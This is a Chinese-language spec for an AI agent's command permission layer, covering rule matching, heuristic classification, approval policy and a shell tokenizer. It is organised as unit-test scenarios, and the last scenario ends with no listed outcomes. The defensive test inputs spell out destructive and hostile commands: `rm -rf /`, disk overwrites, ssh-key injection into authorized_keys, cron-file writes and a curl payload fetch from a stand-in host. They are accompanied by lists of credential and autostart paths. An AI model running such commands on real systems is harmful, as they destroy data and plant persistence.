spec: capability
name: "shadow-execpolicy"
tags: [capability]
satisfies: [REQ-SHADOW-010-POLICY]
---
## 意图

三层权限模型的唯一归属（合约 007）。每个状态变更工具调用（CLI / SDK / subagent 全入口）都流经
这一条管道——这是 032 的接线不变量，任何新入口自行判定权限都是缺陷。按序求值：

1. `rules.rs` — 显式规则（`.rules`）：命令前缀 `allow` / `deny` + 网络端点规则（host[:port]）。
   deny 在**任意命令段边界**生效，所以 `git status; rm x` 不会被前缀规则绕开。
2. `model.rs` — 启发式 `Safe` / `Dangerous` / `Unknown`：危险模式表、已知安全白名单、`find` 写动作
   与 `git --output`（粘连与空格两形）降级、敏感重定向目标族（074）、shell 执行形态类（命令替换 /
   进程替换 / heredoc）。分类只回答三态，「缺失信息」是 `Unknown` 而不是 Safe。
3. `ApprovalPolicy` — `Never` / `Ask`（默认）/ `Granular` 决定 Ask 还是 Allow；`--no-approve` 必须
   真的把 would-ask 短路成 Deny（M4 评审发现过该旗标无效的断层，旗标存在不等于生效）；用户一次
   批准把前缀写进会话 allowlist，但放行仍受整条命令约束。

单源纪律是这份 crate 的抗复发机制（敏感族清单式散落已复发三次：`$()`、`<()`、重定向前缀）：
敏感重定向只由 `SENSITIVE_REDIRECT_FAMILIES` + `is_sensitive_redirect_target` 按路径段判定，新增族
只改表；`split_segments` 每次评估只跑一次，判定路径不得二次拆词；`$((` 算术豁免由
`is_arithmetic_expansion` 单源供给裸位与双引号两条路径，单边改动即红。

`security.rs` 的安全键白名单（HLD §3.3）是**同一份**钥匙清单，`shadow-config` 消费：项目层永不
覆盖这些键，端点覆盖（`base_url`）与密钥同威胁等级。边界：权限层永不清洗内容，sanitizer 永不授予
权限（033）；权限决策事件落会话 JSONL 供 audit 消费，清洗发生在别处。

## 边界

### Allowed Changes

- 本能力契约的变更面：它自己的 crate 与其既有跨层接触点（见下方细化范围）、以及本契约文件本身

细化范围（说明性，不参与边界匹配）：crates/shadow-execpolicy/**：src/{rules,model,security,lib}.rs 及其内联测试模块

能力契约不列路径 glob：guard 把同一份变更集套给目录内全部契约，per-crate 的 glob 会让任一单 crate
提交把其余契约判 not covered；对显式 change set 的机械执法属 task 层契约（agent-spec 项目规则）。

### Forbidden
- 禁把 `env` 计入已知安全白名单（任意命令执行器）
- 禁 `find` 写动作族或 `git --output`（粘连与空格两形）被判 Safe
- 禁敏感重定向目标由散落正则判定；新增族必须只改 `SENSITIVE_REDIRECT_FAMILIES` 一处
- 禁 `$(` / 反引号 / `<(` / `>(` 在可执行位置被判 Safe；双引号内的命令替换同样不得 Safe
- 禁把单引号内、双引号内 `<( … )`、`$((…))` 算术展开、转义 `\`` / `\$(` 当作执行
- 禁在判定路径（`deny_anywhere` / `is_chained_destructive` / `is_safe` / `classify_segments`） 里二次调用 `split_segments`
- 禁已批准前缀豁免链式破坏命令、敏感重定向、`find` 写动作或 `git` 写参数
- 禁网络 allow 规则豁免链式破坏命令与敏感重定向——规则授予的是**可达性**，不是执行权
- 禁把 `<no module>` 之外的猜测式宽松匹配用于敏感族（必须按路径段锚定，禁裸 `contains`）
- 禁项目层 / 未受信层覆盖 `SecurityKey` 分类出的任一键（provider 凭据、telemetry、audit、 sandbox 强制与策略、autoMode、`permissions.mode`、bash 前缀、hooks 命令族、LSP/MCP 服务器族、 敏感叶名、web 搜索凭据、checkpointing、额外工作目录、`proxy.*`、`daemon.*`、`lua.fs_roots`）

## 完成条件

### Rule: rule-layer — 显式规则层

场景: 前缀 allow 匹配 等 6 项见证
  测试:
    过滤: test_prefix_allow
    过滤: test_prefix_deny
    过滤: test_network_rule_decides_network_command
    过滤: test_network_rule_matches_default_port_url
    过滤: test_network_rule_matches_ipv6_endpoint
    过滤: test_network_rule_matches_single_label_host
    过滤: test_network_allow_rule_does_not_exempt_chained_destructive_work
    层级: 单元
  假设 前缀 allow 匹配：allow 规则为 `git status`；前缀 deny 匹配：deny 规则为 `curl`；网络 deny 规则决定网络命令：网络规则 deny `evil.example.com`；默认端口 URL 命中端口限定规则：网络规则 deny `evil.example.com:443`；IPv6 字面量整体识别：网络规则 deny `::1`；单标签主机同样可判定：网络规则 deny `intranet`、allow `build-node`
  当 前缀 allow 匹配：分别用 `git status`、`git status --short`、`git commit` 匹配；前缀 deny 匹配：分别用 `curl -s https://x` 与 `git status` 匹配；网络 deny 规则决定网络命令：evaluate(`curl https://evil.example.com/x`)；默认端口 URL 命中端口限定规则：evaluate(`curl https://evil.example.com/x`)（URL 未写端口）；IPv6 字面量整体识别：evaluate(`curl http://[::1]:8080/health`)；单标签主机同样可判定：分别 evaluate 指向这两个单标签主机的 curl
  那么 以下各条同时成立：
    - 前缀 allow 匹配：前两条命中（整词或空格后接续），`git commit` 不命中
    - 前缀 deny 匹配：前者命中、后者不命中
    - 网络 deny 规则决定网络命令：决策为 Deny（规则层在启发式之前决定）
    - 默认端口 URL 命中端口限定规则：决策为 Deny——省略端口即 scheme 默认端口，常见拼写不得绕开规则
    - IPv6 字面量整体识别：决策为 Deny（`[...]` 整组作 host，端口取 `]:` 之后）
    - 单标签主机同样可判定：deny 目标 Deny、allow 目标 Allow——无点号/非 localhost 的主机不得被丢弃

场景: 非法显式端口不提升为默认端口 等 3 项见证
  测试:
    过滤: test_invalid_explicit_port_not_promoted_to_default
    过滤: test_option_values_cannot_seize_network_endpoint
    过滤: test_option_values_cannot_route_around_deny_multi_candidate
    层级: 单元
  假设 非法显式端口不提升为默认端口：网络规则 allow `cdn.example.com:443`；选项值不得夺取端点槽位：网络规则 deny `evil.com`，策略 Never（否则启发式会掩盖规则层缺口）；多候选 fail-closed：网络规则 deny `db.internal`，策略 Never
  当 非法显式端口不提升为默认端口：分别 evaluate 规范拼写与显式写了非法端口文本的拼写；选项值不得夺取端点槽位：evaluate 形如 `-o out.html`、`-A evil.com`、`-F file=@photo.jpg` 等选项值在前、真实目标在后的命令，以及裸主机 ssh 形态；多候选 fail-closed：evaluate 一条同时含代理选项值与真实 deny 目的地的命令
  那么 以下各条同时成立：
    - 非法显式端口不提升为默认端口：规范拼写 Allow；非法端口文本不获得默认端口语义（不会因该 allow 规则被放行）
    - 选项值不得夺取端点槽位：任一选项值都不成为唯一候选，真实 deny 目标仍被拒绝；裸主机形态仍可判定
    - 多候选 fail-closed：决策 Deny——规则层判定每一个候选，一个 deny 即 deny，单候选 allow 不得整条放行

### Rule: decision-pipeline — 三层求值与决策

场景: 危险操作默认 ask 等 6 项见证
  测试:
    过滤: test_dangerous_ops_default_ask
    过滤: test_allow_rule_passes
    过滤: test_deny_rule_blocks
    过滤: test_safe_command_allowed
    过滤: test_pure_safe_commands_still_allowed
    过滤: test_bare_readonly_verbs_allowed_and_no_approve_not_denied
    过滤: test_bare_verb_widening_does_not_overmatch
    层级: 单元
  假设 危险操作默认 ask：未显式配置的 `rm -rf /` 调用；allow 规则放行：`.rules` 显式 `allow` `git status`；deny 规则拦截：`.rules` 显式 `deny` `curl`；安全命令放行：默认 Ask 策略、规则为空；裸只读动词放行且 no-approve 不误拒：默认 Ask 策略；裸动词放宽不越界：默认 Ask 策略
  当 危险操作默认 ask：进入审批管线；allow 规则放行：发起 `git status` 调用；deny 规则拦截：发起 `curl` 调用；安全命令放行：evaluate `git status` / `ls -la` / `echo hi` / `cat file.txt`；裸只读动词放行且 no-approve 不误拒：逐个 evaluate 裸 `ls`/`pwd`/`whoami`/`date`/`true`/`false`/`printf`/`read`/`printenv`（动词后无尾随空白），随后开 `--no-approve` 再评；裸动词放宽不越界：evaluate `lsfoo`、`pwdx`、`catdog` 与 `ls;rm x`
  那么 以下各条同时成立：
    - 危险操作默认 ask：决策为 `ask` 且事件流含 permission_request
    - allow 规则放行：决策为 `allow` 且工具直接执行
    - deny 规则拦截：决策为 `deny` 且工具被拦截
    - 安全命令放行：分类 Safe 且决策 Allow
    - 裸只读动词放行且 no-approve 不误拒：全部 Safe/Allow；开 no-approve 后仍不被拦成 Deny
    - 裸动词放宽不越界：前三个不判 Safe（前缀词不是同一个命令）；链式形态也不判 Safe

场景: no-approve 拦截 ask 等 4 项见证
  测试:
    过滤: test_no_approve_intercepts_ask
    过滤: test_set_policy_swaps_decision_layer_in_place
    过滤: test_permission_flow_surface_frozen
    过滤: test_network_kind_detected
    层级: 单元
  假设 no-approve 拦截 ask：默认 Ask 模型；运行期切换策略只换决策层：默认 Ask 模型；权限流表面冻结：`Decision` / `Classification` / `ApprovalPolicy` / `PermissionKind` 四个词表；网络命令的 kind 标注：默认 Ask 模型
  当 no-approve 拦截 ask：先 evaluate `rm -rf /`、开启 no-approve 后再评，并读 `evaluate_raw` 与安全命令；运行期切换策略只换决策层：`set_policy(Never)` 后评未知命令、再评 `rm -rf /`，然后切回 Ask；权限流表面冻结：以无通配臂的 match 枚举拼写与标签；网络命令的 kind 标注：evaluate `curl https://example.com`
  那么 以下各条同时成立：
    - no-approve 拦截 ask：开启前 Ask、开启后 Deny；Allow 判定原样通过；`evaluate_raw` 仍区分出 Ask
    - 运行期切换策略只换决策层：切换后未知命令 Allow、危险命令仍分类 Dangerous（启发式表未动）、切回后恢复 Ask
    - 权限流表面冻结：拼写与默认语义固定（新增变体在本测试编译失败即冻结），标签串逐字一致
    - 网络命令的 kind 标注：`kind` 为 Network 且 `permission_kind()` 返回 `network`

### Rule: heuristic-classification — 启发式分类

场景: 危险命令启发式拦截 等 6 项见证
  标签: critical
  测试:
    过滤: test_dangerous_command_heuristic
    过滤: test_sudo_destructive_dangerous
    过滤: test_chained_destructive_segment_caught_by_classifier
    过滤: test_unknown_command_classified
    过滤: test_env_wrapped_rm_not_safe
    过滤: test_readonly_env_removed_safe_unchanged
    层级: 单元
  假设 危险命令启发式拦截：未显式匹配的 `sudo dd of=/dev/sda` 命令；sudo 破坏命令归类危险：默认 Ask 模型；链段破坏命令被分类器捕获：默认 Ask 模型；未知命令归类：一个既非已知安全也非 banned 前缀的命令；env 包裹破坏命令被拦截：默认 Ask 策略，规则为空
  当 危险命令启发式拦截：启发式分类；sudo 破坏命令归类危险：evaluate `sudo rm -rf /` 与 `sudo shutdown -h now`；链段破坏命令被分类器捕获：evaluate `ls; rm -rf /`、`echo hi; dd of=/dev/sda`、`git status; chmod -R 777 /`；未知命令归类：启发式分类；env 包裹破坏命令被拦截：evaluate("env rm -rf /") 与 evaluate("env bash -c 'rm -rf /'")；纯只读命令仍 Allow：evaluate("ls -la /tmp") 与 evaluate("cat /etc/hostname")
  那么 以下各条同时成立：
    - 危险命令启发式拦截：归类为 `dangerous` 且默认转 `ask`
    - sudo 破坏命令归类危险：两条均分类 Dangerous、决策 Ask
    - 链段破坏命令被分类器捕获：每条均分类 Dangerous（逐段扫描命中段首锚定的危险模式）
    - 未知命令归类：归类为 `unknown` 且进入审批而非直接放行
    - env 包裹破坏命令被拦截：返回分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）
    - 纯只读命令仍 Allow：分类为 `Safe` 且决策为 Allow

### Rule: safe-whitelist — 已知安全白名单的边界

场景: git 只读子命令放行 等 6 项见证
  标签: critical
  测试:
    过滤: test_git_readonly_subcommands_allowed
    过滤: test_git_destructive_subcommand_not_allowed
    过滤: test_git_bare_command_not_misclassified
    过滤: test_git_diff_output_not_allowed
    过滤: test_git_output_attached_form_demoted
    过滤: test_git_output_space_form_demoted
    层级: 单元
  假设 git 只读子命令放行：默认 Ask 模型；git 破坏子命令不自动放行：默认 Ask 模型；裸 git 列表动词不误分类：默认 Ask 模型；git 写参数不自动放行：默认 Ask 模型；git --output 粘连形被拦截：默认 Ask 模型；git --output 空格形被拦截：默认 Ask 模型
  当 git 只读子命令放行：evaluate `git status`、`git log --oneline`、`git diff HEAD~1`、`git show HEAD`；git 破坏子命令不自动放行：evaluate `git stash clear`、`git branch -D main`、`git tag -d v1`、`git remote remove origin`；裸 git 列表动词不误分类：evaluate `git branch` 与 `git tag`；git 写参数不自动放行：evaluate `git diff --output=~/.shadow/todo.json` 与 `git log -p --output=src/lib.rs`；git --output 粘连形被拦截：evaluate("git diff --output=/etc/cron.d/evil")；git --output 空格形被拦截：evaluate("git diff --output /etc/cron.d/evil")
  那么 以下各条同时成立：
    - git 只读子命令放行：全部 Allow
    - git 破坏子命令不自动放行：均不被自动 Allow（列表动词只认裸命令）
    - 裸 git 列表动词不误分类：既不 Deny 也不分类 Dangerous
    - git 写参数不自动放行：均不被自动 Allow
    - git --output 粘连形被拦截：分类非 Safe、决策 Ask 或 Deny
    - git --output 空格形被拦截：分类非 Safe、决策 Ask 或 Deny（空格与粘连两形同等处理）

场景: find 只读用法放行 等 4 项见证
  标签: critical
  测试:
    过滤: test_find_readonly_usage_allowed
    过滤: test_find_readonly_unchanged
    过滤: test_find_delete_not_allowed
    过滤: test_all_find_destructive_flags_demoted
    过滤: test_find_fprintf_write_demoted
    层级: 单元
  假设 find 只读用法放行：默认 Ask 模型；find 破坏动作不自动放行：默认 Ask 模型；find 全部写文件参数族均降级：写文件/执行参数集合为 `-delete`、`-exec`、`-ok`、`-execdir`、`-okdir`、`-fprint`、 `-fprintf`、`-fprint0`、`-fls`；find -fprintf 写任意文件被拦截：默认 Ask 模型
  当 find 只读用法放行：evaluate `find . -name '*.rs' -type f -print` 与 `find /tmp -name '*.log'`；find 破坏动作不自动放行：evaluate `find . -delete` 与 `find / -name '*.log' -exec rm {} \;`；find 全部写文件参数族均降级：对集合中每个参数构造 find 命令并求值；find -fprintf 写任意文件被拦截：evaluate("find /etc -name passwd -fprintf /root/.ssh/authorized_keys '%p\\n'")
  那么 以下各条同时成立：
    - find 只读用法放行：分类 Safe 且决策 Allow
    - find 破坏动作不自动放行：均不被自动 Allow
    - find 全部写文件参数族均降级：每条都不分类 Safe 且不自动 Allow
    - find -fprintf 写任意文件被拦截：分类非 Safe、决策为拒绝（Ask 或 Deny）

### Rule: allowlist — 运行时修订与链式守卫

场景: 批准后追加 allowlist 等 6 项见证
  标签: critical
  测试:
    过滤: test_approval_appends_allow_prefix
    过滤: test_approved_prefix_chained_rm_blocked
    过滤: test_deny_rule_survives_prefix_chain
    过滤: test_readonly_chain_keeps_allow_rule
    过滤: test_safe_prefix_followed_by_control_operator_blocked
    过滤: test_allowlist_chain_guard_process_substitution
    层级: 单元
  假设 批准后追加 allowlist：用户批准了一次 `npm install` 调用；批准前缀后链式 rm 被拦截：approve("npm install") 已发生且 allowlist 含 `npm install`；显式 deny 规则不被前缀绕开：deny 规则含 `rm`；只读链保留 allow 规则：allow 规则为 `git status`；安全前缀后接控制符被拦：默认 Ask 模型；allowlist 前缀不自动放行进程替换：已 approve("grep foo")，allowlist 含该前缀
  当 批准后追加 allowlist：修订会话内规则；批准前缀后链式 rm 被拦截：evaluate("npm install lodash && rm -rf /")；显式 deny 规则不被前缀绕开：evaluate("git status; rm -rf /tmp/x")；只读链保留 allow 规则：分别 evaluate 单命令与各段均只读的链，再 evaluate 含破坏段的链；安全前缀后接控制符被拦：evaluate `echo hi; rm -rf /`、`git status; rm -rf .`、`git status\nrm -rf /`、`ls -la | sudo dd of=/dev/sda`、`cat /etc/passwd && sudo shutdown now`；allowlist 前缀不自动放行进程替换：evaluate("grep foo <(rm -rf /)")
  那么 以下各条同时成立：
    - 批准后追加 allowlist：后续同前缀调用不再反复询问
    - 批准前缀后链式 rm 被拦截：决策非 Allow（降级为 Ask/Deny），不执行 rm
    - 显式 deny 规则不被前缀绕开：决策为 Deny（deny 层在任意命令段边界生效）
    - 只读链保留 allow 规则：只读链仍 Allow；含破坏段的链被降级
    - 安全前缀后接控制符被拦：每条均不被自动 Allow
    - allowlist 前缀不自动放行进程替换：决策非 Allow（`is_chained_destructive` 因破坏段阻止放行）

### Rule: tokenizer — 单源拆词器

场景: 尾随控制符不产生空段 等 6 项见证
  标签: critical
  测试:
    过滤: test_split_segments_drops_trailing_control_segment
    过滤: test_quoted_semicolon_grep_not_ask
    过滤: test_quoted_semicolon_grep_not_ask_61
    过滤: test_unquoted_chain_still_detected
    过滤: test_bare_command_substitution_still_splits
    过滤: test_unquoted_command_substitution_not_safe
    过滤: test_bare_arithmetic_expansion_not_split
    过滤: test_double_quoted_arithmetic_unchanged
    过滤: test_double_quote_arithmetic_still_safe
    层级: 单元
  假设 尾随控制符不产生空段：命令以控制符或换行结尾；引号内分号是数据：默认 Ask 模型；真实链式命令仍被识别：默认 Ask 模型；裸命令替换仍拆分并被拦：默认 Ask 模型；裸算术展开不拆分：默认 Ask 模型；双引号内算术与命令替换分道：默认 Ask 模型
  当 尾随控制符不产生空段：split_segments；引号内分号是数据：evaluate `grep ';' /etc/passwd` 与 `git log --grep='fix;x'`；真实链式命令仍被识别：evaluate `echo hi; rm -rf /tmp`；裸命令替换仍拆分并被拦：split_segments 与 evaluate `echo $(rm -rf /)`；裸算术展开不拆分：split_segments 与 classify 处理 `echo $((1+1))` 与 `x=$((2*3))`；双引号内算术与命令替换分道：分别处理 `echo "$((1+1))"` 与 `echo "$(rm x)"`
  那么 以下各条同时成立：
    - 尾随控制符不产生空段：纯空白尾段被丢弃（`ls\n` → 一段、`git status;` → 一段），非空白尾段保留原样
    - 引号内分号是数据：分类 Safe、决策 Allow（引号内 `;` 不触发拆段）
    - 真实链式命令仍被识别：分类非 Safe、决策 Ask 或 Deny
    - 裸命令替换仍拆分并被拦：段数大于 1 且决策非 Allow（Ask 或 Deny）
    - 裸算术展开不拆分：各为一段、分类 Safe、决策 Allow
    - 双引号内算术与命令替换分道：前者一段且 Safe/Allow；后者拆成多段且分类非 Safe

场景: 算术豁免单源 等 2 项见证
  测试:
    过滤: test_arithmetic_exemption_single_source
    过滤: test_escaped_substitution_in_double_quote_inert
    过滤: test_double_quote_literal_semicolon_still_safe
    层级: 守卫
  假设 算术豁免单源：model.rs 生产源码；转义替换与双引号字面量保持惰性：默认 Ask 模型
  当 算术豁免单源：提取 `is_control_byte` 与 `is_command_substitution_byte` 的函数体以及豁免助手 `is_arithmetic_expansion`；转义替换与双引号字面量保持惰性：evaluate `echo "\`id\`"`、`echo "\$(id)"`、`echo "hi; there"`、`echo "a|b"`
  那么 以下各条同时成立：
    - 算术豁免单源：两条判定路径都调用同一豁免谓词，且双括号检查只存在于该助手内（单边改动即红）
    - 转义替换与双引号字面量保持惰性：全部 Safe/Allow，且 `contains_control_operator` 对转义两条返回 false

### Rule: substitution-family — shell 执行形态类

场景: 全部执行形态经安全动词不得 Safe 等 6 项见证
  标签: critical
  测试:
    过滤: test_shell_execution_forms_not_safe
    过滤: test_non_executing_forms_stay_safe
    过滤: test_split_segments_handles_every_documented_form
    过滤: test_double_quote_dollar_paren_not_safe
    过滤: test_double_quote_backtick_not_safe
    过滤: test_double_quote_download_exec_not_safe
    过滤: test_double_quote_command_substitution_still_blocked
    过滤: test_double_quote_backtick_still_blocked
    过滤: test_split_segments_double_quote_command_substitution
    过滤: test_single_quote_dollar_paren_inert
    过滤: test_single_quote_process_substitution_inert
    过滤: test_quoted_data_still_safe_regression
    层级: 单元
  假设 全部执行形态经安全动词不得 Safe：表中每条命令都以只读安全动词开头；非执行构造保持 Safe：默认 Ask 模型；拆词器对每个执行形态都拆分：上述执行形态表；双引号内命令替换被拦：默认 Ask 策略，规则为空；单引号内替换惰性：默认 Ask 模型
  当 全部执行形态经安全动词不得 Safe：evaluate 裸命令替换、裸反引号、双引号命令替换、双引号反引号、`<(`、`>(`、`2>(`、 参数展开内嵌命令替换、未引号 heredoc 内命令替换；非执行构造保持 Safe：evaluate `echo "$((1+1))"`、`echo $[1+1]`、`echo '$(rm -rf /)'`、`echo "<(rm -rf /)"`、 `ls > /tmp/x`、`echo hi > (foo)`；拆词器对每个执行形态都拆分：逐条调用 `split_segments` 并与 `is_control_byte` / `is_command_substitution_byte` 的文档枚举对照；双引号内命令替换被拦：evaluate `echo "$(rm -rf /)"`、`ls "$(rm -rf /tmp/x)"`、`echo "\`rm -rf /\`"`、 `printf "$(curl http://evil.example/payload)"`；拆词器在双引号内拆分命令替换：split_segments(`echo "$(rm -rf /)"`) 与 split_segments(`echo "\`id\`"`)；单引号内替换惰性：evaluate `echo '$(rm -rf /)'`、`echo '<(rm -rf /)'`
  那么 以下各条同时成立：
    - 全部执行形态经安全动词不得 Safe：每条分类均非 Safe、决策为拒绝（Ask 或 Deny，不自动 Allow）
    - 非执行构造保持 Safe：每条分类 Safe、决策 Allow（不误伤）
    - 拆词器对每个执行形态都拆分：每条段数均大于 1，且文档枚举与该表一一对应（新增形态未入表即红）
    - 双引号内命令替换被拦：每条分类非 Safe、决策为拒绝（双引号内命令替换在 POSIX shell 下仍执行）
    - 拆词器在双引号内拆分命令替换：段数均大于 1（双引号内命令替换起点视为控制符）
    - 单引号内替换惰性：分类 Safe、决策 Allow（单引号内为数据）

场景: 双引号内进程替换惰性 等 3 项见证
  测试:
    过滤: test_double_quote_process_substitution_inert
    过滤: test_redirect_with_space_not_split
    过滤: test_safe_whitelist_verbs_unchanged
    层级: 单元
  假设 双引号内进程替换惰性：默认 Ask 模型；重定向后接空白不拆分：默认 Ask 模型；白名单动词未被回归改动：默认 Ask 模型
  当 双引号内进程替换惰性：evaluate `echo "<(rm -rf /)"` 与 `echo ">(rm -rf /)"`；重定向后接空白不拆分：evaluate `echo hi > (foo)` 与 `ls > /tmp/x`；白名单动词未被回归改动：evaluate `ls -la` 与 `git status`
  那么 以下各条同时成立：
    - 双引号内进程替换惰性：分类 Safe、决策 Allow（双引号内进程替换为字面量）
    - 重定向后接空白不拆分：分类 Safe、决策 Allow（`>` 后接空白是重定向）
    - 白名单动词未被回归改动：分类 Safe、决策 Allow

### Rule: single-split — 每命令单次拆词

场景: 判定路径不自行二次拆词 等 4 项见证
  标签: critical
  测试:
    过滤: test_judgement_paths_do_not_resplit
    过滤: test_evaluate_raw_splits_once
    过滤: test_chained_command_single_split_equivalent
    过滤: test_safe_command_single_split_equivalent
    层级: 守卫
  假设 链式与替换在单次拆词路径下仍拒绝：默认 Ask 策略；安全命令单次拆词仍 Allow：默认 Ask 策略
  当 判定路径不自行二次拆词：扫描 `deny_anywhere` / `is_chained_destructive` / `is_safe` 的实现；evaluate_raw 恰拆一次：对同一命令执行 evaluate_raw 并以可观察计数/等价结构断言；链式与替换在单次拆词路径下仍拒绝：evaluate `git status; rm -rf .`、`echo $(rm -rf /)`、`grep foo <(rm -rf /)`；安全命令单次拆词仍 Allow：evaluate `git status`、`ls -la`、`grep ';' /etc/passwd`
  那么 以下各条同时成立：
    - 判定路径不自行二次拆词：三个判定路径内部不调用 `split_segments`（段由 `evaluate_raw` 单次计算传入）
    - evaluate_raw 恰拆一次：该次评估内 `split_segments` 恰被调用一次
    - 链式与替换在单次拆词路径下仍拒绝：三条决策均非 Allow
    - 安全命令单次拆词仍 Allow：分类 Safe、决策 Allow

### Rule: sensitive-redirect — 敏感目标重定向按类拦截

场景: 认证文件重定向被拒 等 6 项见证
  标签: critical
  测试:
    过滤: test_redirect_to_auth_files_dangerous
    过滤: test_redirect_to_shell_and_credential_targets
    过滤: test_redirect_to_device_dangerous
    过滤: test_redirect_variants_dangerous
    过滤: test_proc_sysrq_write_not_safe
    过滤: test_autostart_and_launchagent_redirect_targets_demoted
    过滤: test_docker_kube_redirect_targets_demoted
    层级: 单元
  假设 设备与系统树重定向被拒：默认 Ask 模型；会话持久化族重定向被拒：默认 Ask 模型；注册表与集群凭据目录重定向被拒：默认 Ask 模型
  当 认证文件重定向被拒：对 `echo ssh-rsa AAAA evil@host >> ~/.ssh/authorized_keys`、`echo key > authorized_keys`、 `echo x >> ~/.bashrc`、`echo x > .gitconfig` 求值；启动配置与凭证族重定向被拒：对 `.profile`、`.zshrc`、`.npmrc`、`.pypirc`、`.cargo/credentials`、`.netrc`、 `.aws/credentials`、`.git/hooks/pre-commit`、crontab spool 路径、`/etc/cron.d/` 的重定向求值；设备与系统树重定向被拒：对 `echo 1 > /dev/sda`、`echo 1 >> /dev/sda`、`echo x>/dev/sda`、`echo 1 2>>/dev/sda`、 `echo x &>/dev/sda`、`echo 1 > /dev/rdisk0`、`echo hi >/etc/shadow`、`printf x > /boot/efi`、 `cat /dev/zero > /dev/nvme0n1`、`sudo echo 1 > /dev/sda` 求值；内核控制文件写入被拦截：evaluate("echo b > /proc/sysrq-trigger") 与 evaluate("echo 1 > /proc/sys/vm/drop_caches")；会话持久化族重定向被拒：对 `.config/autostart/`、`.config/autostart-scripts/`、`.config/systemd/user/`、 `.local/share/systemd/user/`、`.local/share/applications/`、`.config/plasma-workspace/`、 `.xinitrc`、`.xsessionrc`、`Library/LaunchAgents/` 下文件的重定向求值；注册表与集群凭据目录重定向被拒：对 `.docker/config.json`、`.kube/config`、`.config/gh/hosts.yml`、`.config/gcloud/credentials.db` 的重定向求值
  那么 以下各条同时成立：
    - 认证文件重定向被拒：每条分类 Dangerous、决策 Deny（不是 Allow、不是 Ask）
    - 启动配置与凭证族重定向被拒：全部 Dangerous / Deny
    - 设备与系统树重定向被拒：每条分类 Dangerous、决策 Ask 或 Deny（不自动 Allow）
    - 内核控制文件写入被拦截：分类非 `Safe`，决策为 Ask 或 Deny
    - 会话持久化族重定向被拒：每条不自动 Allow（决策为 Ask）
    - 注册表与集群凭据目录重定向被拒：每条决策为 Ask（目录族匹配，不再因只比较末段而成为死条目）

场景: 判定链按序生效 等 6 项见证
  测试:
    过滤: test_redirect_guard_precedence_chain
    过滤: test_approved_prefix_with_sensitive_redirect_demoted
    过滤: test_family_table_extension_single_source
    过滤: test_redirect_operator_forms_all_covered
    过滤: test_benign_redirect_stays_safe
    过滤: test_benign_redirect_unchanged
    过滤: test_quoted_redirect_operator_is_data
    层级: 单元
  假设 判定链按序生效：同一命令分别叠加三种前置状态（无规则 / 显式 deny `echo` 规则 / 会话 allowlist 批准 echo）；已批准前缀不能豁免敏感重定向：会话 allowlist 已批准 `echo` 前缀；家族表可扩展走单源路径：一个合成新目标族仅加入 `is_sensitive_redirect_target` 的表；良性重定向不回归：默认 Ask 模型；引号内的重定向符号是数据：默认 Ask 模型
  当 判定链按序生效：对 `echo x >> ~/.bashrc` 与 `echo x > /tmp/out.txt` 分别求值；已批准前缀不能豁免敏感重定向：`echo payload >> ~/.ssh/authorized_keys` 求值；家族表可扩展走单源路径：对该族路径求值并扫描 model.rs 生产源码；重定向形态族全覆盖：`redirect_targets` 对同一敏感目标分别用 `>`、`>>`、`&>`、`&>>`、`1>`、`2>`、`2>>`、 `<>`、`>|` 与无空格紧贴形式求值；良性重定向不回归：对 `echo x > /tmp/out.txt`、`echo x > ./notes.md`、`echo x > /dev/null` 求值；引号内的重定向符号是数据：对 `echo ">> ~/.bashrc"` 与 `grep '>' file` 求值
  那么 以下各条同时成立：
    - 判定链按序生效：无规则时前者 Dangerous 后者 Safe；deny 规则存在时两条均 Deny； allowlist 批准时前者仍被本守卫降级、后者 Allow
    - 已批准前缀不能豁免敏感重定向：不因 allowlist 放行（Dangerous/Deny）
    - 家族表可扩展走单源路径：该目标判 Dangerous，且该字面量只出现在单源函数体内（新增族零散落）
    - 重定向形态族全覆盖：每种形态都提取到该目标并判 Dangerous（漏一种即失败）
    - 良性重定向不回归：保持 Safe / Allow（`/dev/null` 明确非敏感）
    - 引号内的重定向符号是数据：引号内形态不触发本守卫（分类不因此变 Dangerous）

场景: HOME 归一化覆盖波浪号与变量 等 4 项见证
  测试:
    过滤: test_redirect_home_normalization
    过滤: test_sensitive_family_matches_windows_separator
    过滤: test_sensitive_family_segment_anchoring
    过滤: test_every_family_is_matchable
    层级: 单元
  假设 族表每条都可被具体路径命中：`SENSITIVE_REDIRECT_FAMILIES` 与覆盖路径表
  当 HOME 归一化覆盖波浪号与变量：对 `~/.ssh/authorized_keys`、`$HOME/.ssh/authorized_keys`、相对 `.ssh/authorized_keys` 三种写法的重定向求值；Windows 反斜杠分隔符同源命中：判定 `.cargo\config.toml`、`~\.ssh\id_rsa`、`$HOME\.aws\credentials` 与对应正斜杠拼写；族匹配按路径段锚定：判定相对系统树拼写（`etc/passwd`、`var/spool/cron/job`）与项目内伪命中（`notes.key/x/dev/null` 形态）；族表每条都可被具体路径命中：逐条比对长度并判定每个覆盖路径
  那么 以下各条同时成立：
    - HOME 归一化覆盖波浪号与变量：三种写法均命中认证族（归一化后同一目标）
    - Windows 反斜杠分隔符同源命中：反斜杠写法与正斜杠写法同样命中敏感族
    - 族匹配按路径段锚定：相对系统树按根锚定仍命中（fail-closed）；中段骑乘与深层 `dev/` 不命中
    - 族表每条都可被具体路径命中：两表等长（新增族必须加一行）且每条族都被自己的路径命中（死条目即红）

### Rule: single-source-guard — 判定单源结构守卫

场景: 敏感路径字面量不允许散落正则 等 2 项见证
  标签: critical
  测试:
    过滤: test_sensitive_targets_single_source
    过滤: test_single_source_guard_detects_scattered_literal
    层级: 守卫
  假设 守卫能抓回旧形态：合成的散落形态（安全分类函数体内含敏感路径字面量）
  当 敏感路径字面量不允许散落正则：用函数体提取手法扫描 model.rs 生产源码的判定函数体；守卫能抓回旧形态：对其运行同一守卫
  那么 以下各条同时成立：
    - 敏感路径字面量不允许散落正则：这些函数体内不出现敏感路径字面量，字面量只存在于单源判定函数体内
    - 守卫能抓回旧形态：被标记违反（守卫非空转）

### Rule: network-variant — 网络规则动词变体

场景: 绝对路径动词命中网络 deny 等 2 项见证
  标签: critical
  测试:
    过滤: test_absolute_path_verb_hits_network_deny
    过滤: test_env_prefix_curl_network_denied
    层级: 单元
  假设 绝对路径动词命中网络 deny：网络 deny 规则含 host "evil.example.com"；env 前缀 curl 不被放行：网络 deny 规则含 host "evil.example.com"
  当 绝对路径动词命中网络 deny：evaluate("/usr/bin/curl https://evil.example.com/x")；env 前缀 curl 不被放行：evaluate("env curl https://evil.example.com/x")
  那么 以下各条同时成立：
